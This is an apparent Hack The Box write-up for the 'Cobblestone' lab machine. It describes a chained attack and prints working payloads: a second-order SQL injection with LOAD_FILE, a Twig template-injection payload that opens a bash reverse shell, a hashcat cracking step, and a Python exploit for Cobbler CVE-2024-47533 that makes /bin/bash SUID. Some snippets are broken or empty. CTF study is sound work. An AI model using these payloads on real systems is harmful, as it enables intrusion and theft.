# Cobblestone

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-095E0CDA9456A239`
> Repository: momenbasel/htb-writeups
> Original path: machines/insane/Cobblestone/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/insane/Cobblestone/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Hack The Box
**Difficulty:** insane

## Description

Cobblestone is a multi-stage web-to-root Insane chain on Debian 12. Subdomain fuzzing reveals two vhosts: vote.cobblestone.htb (SQL injection) and deploy.cobblestone.htb (admin panel + Twig SSTI). The attack chains: 1. Second-order SQLi in the vote subdomain 2. MySQL LOAD_FILE to read server-side files including admin source / session secrets 3. Stored XSS to steal admin session 4. Twig template injection on the deploy panel for RCE 5. Hash cracking for SSH lateral 6. Cobbler XMLRPC API (CVE-2024-47533) binding to 127.0.0.1:25151 and running as root, exploited for final root

## Concept

Cobblestone is a multi-stage web-to-root Insane chain on Debian 12. Subdomain fuzzing reveals two vhosts: vote.cobblestone.htb (SQL injection) and deploy.cobblestone.htb (admin panel + Twig SSTI). The attack chains: 1. Second-order SQLi in the vote subdomain 2. MySQL LOAD_FILE to read server-side files including admin source / session secrets 3. Stored XSS to steal admin session 4. Twig template injection on the deploy panel for RCE 5. Hash cracking for SSH lateral 6. Cobbler XMLRPC API (CVE-2024-47533) binding to 127.0.0.1:25151 and running as root, exploited for final root

## Objective

Reproduce the documented solution for Cobblestone and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/4 snippets parsed; none executed.

## Indicators

- vhost fuzzing (ffuf -H "Host: FUZZ.cobblestone.htb")
- Second-order SQL injection (payload stored, executed on later request)
- MySQL LOAD_FILE('/path/to/file') for arbitrary file read (requires FILE privilege)
- Stored XSS to capture admin cookie / token
- Twig SSTI via {{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
- bcrypt/argon2 hash cracking
- CVE-2024-47533 - Cobbler XMLRPC unauth code execution via cobblerd on localhost

## Tools

nmap, ffuf, python, file, hashcat

## Phases

### analysis: 2. Second-Order SQLi

vote.cobblestone.htb registration accepts a comment field. The comment is later embedded in a SELECT on the admin moderation page: Register with comment: The next time the admin page renders, the payload reads /var/www/deploy/.env and embeds the contents in the rendered HTML.

Documented artifact:
SELECT * FROM comments WHERE author = ''

**Expected:** x', (SELECT LOAD_FILE('/var/www/deploy/.env'))) -- -

### analysis: 3. Stored XSS for Admin Cookie

A different field on vote allows HTML through a regex bypass. Inject: Admin loads moderation page -> cookie exfiltrated.

Documented artifact:

### analysis: 4. Twig SSTI on Deploy Panel

Authenticated as admin, the deploy panel renders a Twig template from a user-supplied "Deployment Description": Shell as www-deploy.

**Expected:** {{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("bash -c 'bash -i >& /dev/tcp/{target_ip}/4444 0>&1'")}}

### analysis: 5. Hash Crack & SSH

Database dump reveals bcrypt hashes:

```bash
hashcat -m 3200 hashes.txt rockyou.txt
# user : 
ssh user@cobblestone.htb
```

### analysis: 6. Cobbler XMLRPC CVE-2024-47533 (Root)

Enumerate: CVE-2024-47533: an xmlrpc_methods permission check is missing for background_* tasks; combined with token forgery via login() with empty creds in default config: /bin/bash -p -> uid 0.

```bash
ss -ltnp | grep 25151
# 127.0.0.1:25151  cobblerd (root)
```

### analysis: 6. Cobbler XMLRPC CVE-2024-47533 (Root) (command 2)

Enumerate: CVE-2024-47533: an xmlrpc_methods permission check is missing for background_* tasks; combined with token forgery via login() with empty creds in default config: /bin/bash -p -> uid 0.

```python
import xmlrpc.client
c = xmlrpc.client.ServerProxy('http://127.0.0.1:25151')
token = <REDACTED_SECRET>'', '')
# Trigger background_buildiso with attacker-controlled args that invoke shell
c.background_buildiso({'iso':'/tmp/p.iso','profiles':'$(chmod +s /bin/bash)'}, token)
```

## Lessons Learned

- Second-order SQLi is harder to detect with off-the-shelf scanners; manual review of stored-then-rendered fields is necessary.
- LOAD_FILE requires the FILE privilege on MySQL - default installs sometimes have it; CTF boxes almost always do.
- Twig SSTI payloads have stabilised around _self.env.registerUndefinedFilterCallback("system") - one of the most reliable PHP-side SSTI primitives.
- Cobbler XMLRPC on localhost is a recurring "root by trust" - the daemon trusts unauthenticated localhost callers.
- Chained Insane boxes reward careful vhost enumeration; every distinct vhost is a separate attack surface.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/insane/Cobblestone/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/insane/Cobblestone/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
